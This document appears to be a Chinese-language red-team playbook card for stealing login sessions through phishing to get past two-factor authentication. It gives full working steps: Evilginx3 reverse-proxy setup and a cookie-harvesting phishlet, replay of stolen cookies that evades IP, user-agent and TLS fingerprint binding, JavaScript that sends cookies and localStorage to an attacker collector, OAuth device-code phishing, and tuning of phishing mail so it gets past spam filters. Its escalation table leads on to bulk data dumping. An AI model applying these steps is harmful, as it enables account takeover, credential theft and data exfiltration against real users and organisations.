---
name: phishing-session-takeover
aliases: ["密码对了卡在动态码", "过不去2FA有什么招", "用反代把Cookie拿到手", "有Cookie能不能直接进后台", "短信验证码收不到怎么办"]
description: >-
  密码有了但过不去 2FA、要用钓鱼拿会话而不是密码、仿站/克隆登录页、Evilginx 反向代理、
  要拿 Cookie 直接接管后台时用。触发：口令已确认正确但卡在 6 位 OTP / 硬件 key / 短信码、
  目标登录后认的是 Cookie 会话、内网有投递面（SMTP / IM / 工单）、或站内有 XSS 可植诱饵。
  产出：一条实测可用的会话 Cookie（附访问到登录后私有接口的回放证据），或明确的
  credential-only / beacon-only 结论。
group: auth
chain_stage: ③ 生命周期·会话劫持
absorbed:
  - evilginx-phishing
  - session-cookie-hijack
  - oauth-device-code-phishing
version: 1.0.0
---

# 钓鱼会话接管（拿 Cookie，不拿口令）

## 一、触发信号

- 登录要 6 位 OTP / 硬件 key（FIDO2）/ 短信码，**口令已拿到但进不去**——第二因子不在地面可绕面上。
- 目标有对外登录页，登录后认的是 **Cookie 会话**（`Set-Cookie: SID=…` / `JSESSIONID` / `satoken`），不是纯 `Authorization: Bearer` JWT。
- 内网钓鱼可用：有 SMTP 出口、企业 IM（钉钉/企微/飞书）、工单或审批系统能发通知；或站内已有存储型 XSS 可植诱饵。
- 已控一台同域或同可信域的机器，能做 Evilginx 反代落点、能签下真证书。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `session-captured` | 拿到可用会话 Cookie，且用它访问到**登录后才能看到的页面/接口**（回 200 并含该账号私有数据，如 `/api/me` 回用户名+邮箱） | Cookie 全文 + 回放请求 + 一行私有数据 |
| `credential-only` | 只拿到口令（且确认口令正确），登录仍卡在 2FA 页 | 口令 + 2FA 页面响应 + 缺的那个因子 |
| `beacon-only` | 只拿到点击/回连（访客进了仿站、collector 有请求），既无凭据也无票 | 点击日志 + 明确写"无凭据" |
| `false-positive` | 票已过期、绑定 IP/UA 的票重放回 401/403、或票属于自己注册的测试号 | 401/403 响应 + 过期/归属证据 |

硬门槛：① 会话必须以**登录后私有接口**为准，只回登录页 HTML 一律降档；② 只有 `Set-Cookie` 落盘不叫捕获；③ 票必须能追到具体人，自己注册的号 `self_created=true` 只留痕不计分。

## 三、命令

### 3.1 克隆与反代（Evilginx3）

```bash
mkdir -p /opt/phish && cd /opt/phish && git clone https://github.com/kgretzky/evilginx2.git evilginx3 && cd evilginx3 && make
./evilginx -p ./phishlets -t ./redirectors -developer   # 或直接下 release 二进制

# —— 以下是 evilginx 交互式 shell 里逐条敲 ——
config domain <DOMAIN>                 # 仿站主域；DNS A 记录先指向 <VPS>
config ipv4 <VPS>
config unauth_url https://<TARGET>/    # 未命中 lure 的访客一律 302 回真站，降可疑度
phishlets hostname <phishlet> login.<DOMAIN>   # 反代入口必须是被证书覆盖的 FQDN
phishlets enable <phishlet>                    # 触发 Let's Encrypt 自动签发（80 与 443 都要公网可达）
lures create <phishlet>
lures edit 1 redirect_url https://<TARGET>/dashboard
lures get-url 1                                # 投递链接，形如 https://login.<DOMAIN>/<uuid>
sessions                                       # 捕获到的会话与 token 全在这
```

phishlet 的 `auth_tokens` 段决定"哪些 Cookie 被抽走、哪些透传"，是会话取回的唯一入口：

```yaml
proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: '<TARGET_DOMAIN>', session: true, is_landing: true}
  - {phish_sub: 'sso',   orig_sub: 'sso',   domain: '<TARGET_DOMAIN>', session: true}
sub_filters:                                   # 替换页面里的真实域名，漏了就 404 / 白屏
  - {triggers_on: 'login.<TARGET_DOMAIN>', orig_sub: 'login', domain: '<TARGET_DOMAIN>',
     search: 'https://login\.<TARGET_DOMAIN>', replace: 'https://{hostname}',
     mimes: ['text/html','application/json','application/javascript']}
auth_tokens:
  - domain: '.<TARGET_DOMAIN>'                 # 前导点别丢：票落父域还是子域，写错就抽不到
    keys:
      - {name: 'SID',  phishable: true}        # 会话票，必须 true
      - {name: 'SSID', phishable: true}
      - {name: 'CSRF', phishable: false}       # 一次性防伪票，抽了反而导致回放失败
credentials: {username: {key: 'identifier', search: '(.*)'}, password: {key: 'password', search: '(.*)'}}
```

手动签证书（autocert 不可用或 80 不通时，evilginx 只认这个目录结构）：

```bash
sudo certbot certonly --standalone -d login.<DOMAIN> --agree-tos -m ops@<DOMAIN>
sudo install -D /etc/letsencrypt/live/login.<DOMAIN>/fullchain.pem /root/.evilginx/crt/login.<DOMAIN>/fullchain.pem
sudo install -D /etc/letsencrypt/live/login.<DOMAIN>/privkey.pem   /root/.evilginx/crt/login.<DOMAIN>/privkey.pem
```

克隆注意点：
- 资源去重：`cdn` / `static` / 图片子域一并加进 `proxy_hosts`；图标字体删掉 `link rel=icon` 减噪声。
- 资源替换：`sub_filters` 必须覆盖 `html/json/js`，SPA 的 `baseURL` 藏在 js 里，漏了就是"填完账号页面不动"；仿站 FQDN 还要**逐字符**被证书 SAN 覆盖（`*.<DOMAIN>` 只覆盖一级）。

### 3.2 会话取回

```bash
sessions          # evilginx 里看捕获项：Cookie 明文全在 auth_tokens 抽到的那几行；`sessions 1` 看单条细节
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
S='SID=<SID>; SSID=<SSID>; HSID=<HSID>'
# 重放到目标：Cookie 头 + UA 必须与受害者浏览器一致
curl -sk -o /dev/null -w 'me:%{http_code} %{size_download}\n' 'https://<TARGET>/api/me' \
  -H "Cookie: $S" -H "User-Agent: $UA" -H 'Accept: application/json' -H 'Referer: https://<TARGET>/'
curl -sk -c /tmp/jar -b /tmp/jar -H "User-Agent: $UA" -H "Cookie: $S" 'https://<TARGET>/api/user/info' -o /tmp/me.json && head -c 400 /tmp/me.json
```

IP / UA 绑定票的绕法：

```bash
# 1) 同出口：从与受害者同国同网段的 <VPS> 出，别用本机出口
ssh -D 1080 -N -f root@<VPS>
curl -sk --socks5-hostname 127.0.0.1:1080 -H "Cookie: $S" -H "User-Agent: $UA" 'https://<TARGET>/api/me'
# 2) 同 UA 字符串 + 补齐指纹头（服务端比的常常不是 UA 整串，而是这一套组合）
curl -sk 'https://<TARGET>/api/me' -H "Cookie: $S" -H "User-Agent: $UA" \
  -H 'sec-ch-ua: "Chromium";v="126", "Google Chrome";v="126", "Not-A.Brand";v="99"' \
  -H 'sec-ch-ua-platform: "Windows"' -H 'Accept-Language: zh-CN,zh;q=0.9'
# 3) 还比 TLS/JA3：用 curl-impersonate，别用裸 curl
curl_chrome126 -sk 'https://<TARGET>/api/me' -H "Cookie: $S"
# 4) 判"到底绑了什么"：一次只改一项——换 IP 401 且换 UA 200 ⇒ 绑 IP；反过来 ⇒ 绑 UA；都 401 ⇒ 票已过期
```

### 3.3 替代路线（不依赖反代）

```bash
# A. 伪造登录页 + JS 直传；页面能托管在目标同源时最稳（XSS / SVG 上传 / 富文本）
fetch('https://<DOMAIN>/c',{method:'POST',mode:'no-cors',keepalive:true,
  body:JSON.stringify({u:location.href,c:document.cookie,l:JSON.stringify(localStorage)})})
#   同源时不必偷 HttpOnly 票，直接代打业务接口外带：await fetch('/api/user/export',{credentials:'include'}).then(r=>r.text()).then(t=>navigator.sendBeacon('https://<DOMAIN>/c',t))

# B. OAuth 设备码钓鱼：诱导受害者在真站确认 user_code，票直接进我们手里（他没输任何密码）
curl -sk -X POST 'https://<TARGET>/oauth/device/code' -d 'client_id=<CLIENT_ID>&scope=openid profile offline_access'
#   → device_code + user_code + verification_uri；把 verification_uri?user_code=<CODE> 投出去
curl -sk -X POST 'https://<TARGET>/oauth/token' \
  -d 'grant_type=urn:ietf:params:oauth:grant-type:device_code&device_code=<DEVICE_CODE>&client_id=<CLIENT_ID>'

# C. code / initData 窃取：回调域可控就把 code 收下来自己换票
curl -sk 'https://<TARGET>/callback?code=<CODE>&state=<STATE>'                                 # 落到我们的 collector
curl -sk -X POST 'https://<TARGET>/oauth/token' -d 'grant_type=authorization_code&code=<CODE>&redirect_uri=<OUR_REDIRECT>&client_id=<CLIENT_ID>'
curl -sk 'https://<TARGET>/api/me' -H 'X-Init-Data: <INIT_DATA>'                               # Telegram WebApp / 小程序 initData
```

站内 XSS 直读 `document.cookie` / `localStorage` 并外带的那一支，完整命中判据在 `http/xss-to-admin`；本卡只借它补齐**同一受害者的**会话。

### 3.4 投递

```bash
# 仿站域名命名：人眼可信 + 证书签得下来；别用 <TARGET>-login.cn 这种一眼假的
#   login-<TARGET_SHORT>-sso.<DOMAIN>   sso-<TARGET_SHORT>.<DOMAIN>   m365-<TARGET_SHORT>.<DOMAIN>
dig +short A login.<DOMAIN> @8.8.8.8                              # 必须已解析到 <VPS>
openssl s_client -connect login.<DOMAIN>:443 -servername login.<DOMAIN> </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -ext subjectAltName               # 判 SAN 是否覆盖该 FQDN

# 发信侧三项自检：不过这三项，邮件直接进垃圾箱，投递全废
dig +short TXT <DOMAIN> | tr -d '"' | tr ' ' '\n' | grep -E '^v=spf1|include:|ip4:'   # SPF 里有没有 <VPS>
dig +short TXT _dmarc.<DOMAIN>                                                        # DMARC 策略（p=none 也得有）
dig +short TXT default._domainkey.<DOMAIN>                                           # DKIM 公钥存在
dig +short -x <VPS>                                                                  # rDNS 与 HELO 域尽量一致

# 用 mail-tester 打分（10 分再对真实目标发）
swaks --to <TESTID>@srv1.mail-tester.com --from no-reply@<DOMAIN> --server <VPS>:587 \
  --auth LOGIN --auth-user no-reply@<DOMAIN> --auth-password '<PASS>' \
  --h-From: '"IT 服务台" <no-reply@<DOMAIN>>' --h-Subject: '账号安全验证' \
  --body 'https://login.<DOMAIN>/<uuid>' --dump-mail > /tmp/msg.eml
# 打开 https://www.mail-tester.com/?<TESTID> 看分；SPF/DKIM/DMARC 任一 fail 先修 DNS 再投
# 到达率：新域名（<30 天）URL 信誉≈0，纯链接最先进隔离区 → 附件走 HTML/PDF（内含链接），正文只留"请在附件中打开"
# 链接必须用已解析 + 证书链完整 + 无痕浏览器自测过的域名，先自测再投
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| `session-captured`（票能打登录后私有接口） | 进后台先做六件事（上传/SQL/用户表/AKSK/SSO/命令执行点） | `authz/admin-console-postauth` |
| `session-captured` + 列表接口带 `total` | 直接拖库，先算覆盖率 | `biz/api-bulk-dump` |
| `credential-only`（口令对、卡 2FA） | 不钓鱼绕闸（豁免账号 / 步进跳过 / 响应篡改） | `auth/mfa-bypass` |
| `beacon-only`（只拿到点击） | 回头做站内存储型 XSS，从业务页面拉后台会话 | `http/xss-to-admin` |
| 票 3–5 分钟轮换、来不及用 | 先抓 refresh token 续命；或改投 OAuth device code | 本卡 §3.3 B |

## 五、常见假阴性

1. **会话票绑 IP，但只在登录时校验**——登录成功后再从别的出口重放照样 200。别看到"绑定 IP"就放弃，先直接重放一次再判。
2. **UA 比对的是浏览器指纹，不是完整 UA 字符串**——服务端看 `sec-ch-ua` 家族 + `Accept-Language` + `Accept-Encoding` 的组合；只改 `User-Agent` 仍 401 时把这几头补齐再试。
3. **票是 `HttpOnly`，站内 XSS 读不到 `document.cookie`**——不等于拿不到：同源 `fetch(credentials:'include')` 能代打业务接口，反代能直接抽出 `HttpOnly` 票。
4. **目标做 token 轮换，旧票 5 分钟内失效**——捕获后 60 秒内必须打出第一个登录后请求，手慢被判失效会误记成"钓到假票"。
5. **反代被目标 CSP `form-action 'self'` 拦住**——浏览器拒绝把表单提交到仿站域，点登录毫无反应。解法：clone 页面自己托管（不带目标 CSP），或在 `sub_filters` 里替换掉 CSP 头；同时 `sessions` 里 token 为空多半是 `auth_tokens` 的 domain 写成 `login.<TARGET_DOMAIN>`（实际票落在 `.<TARGET_DOMAIN>`），按 DevTools 里真实 `Set-Cookie` 的 name/domain 改。

## 六、清理与留痕

- 仿站一键下线：`lures delete <id>` → `phishlets disable <phishlet>` → 删 DNS 的 `A` 记录（不留 302 兜底）→ `sudo certbot revoke --cert-path /etc/letsencrypt/live/login.<DOMAIN>/cert.pem`，再删 `crt/<hostname>` 目录。
- 进程与文件：`pkill -f evilginx`；删 `/opt/phish` 与 `/root/.evilginx`（里面是全部捕获会话，最高敏物），确认 `ls ~/.evilginx` 已空。
- 投递留痕：每封信留原始 EML（`swaks --dump-mail` 输出或 MTA 的 `Maildir/cur/*`），含完整头，供报告对照 SPF/DKIM/DMARC 结论。
- 会话票入库：`redteam_credential_add`（`secret_type=token`、`host=<TARGET>`、`secret_value=<完整 Cookie>`、`note` 写清**过期时间与绑定条件**（IP/UA/轮换周期）），这是后续能否复用的唯一依据；时间线落 `runs/03-phish.md`——投递 / 点击 / 捕获 / 首次成功重放 / 票过期，五个时间点一行。
- 收工前必删：collector 里的原始表单内容、导出的 `sessions` CSV、仿站页面副本——这些不是证据，是二次泄露源。

## 七、与相邻卡的分工

| 卡 | 管什么 | 边界 |
|---|---|---|
| `auth/mfa-bypass` | **不钓鱼**绕过第二因子（豁免账号 / 响应篡改 / 步进跳过 / 自有绑定） | 地面能绕的归它；本卡只管"绕不动就把人骗过来" |
| `http/xss-to-admin` | **站内**拿会话（存储型 XSS 打后台 collector） | 它的入口是已有 XSS；本卡入口是投递面 |
| `auth/credential-attack` | 只管**口令**（撞库 / 喷洒 / 默认口令） | 拿到口令即交接，2FA 之后的事不在它范围 |
| `auth/session-token-lifecycle` | 票到手之后的**固定 / 轮换 / 失效**判定 | 本卡交出一张"能用的票"，它判这张票能活多久 |
| `authz/admin-console-postauth` | 进后台之后能变成什么 | 本卡只把门推开，进门后的收割归它 |
| 本卡 | **站外把会话骗过来** | 不写口令爆破，不写站内 XSS 命中判据 |

本卡只负责"把会话从受害者浏览器搬到我们手里"；票到手之后的授权面收割、数据拖取、持久化全部交下游卡。
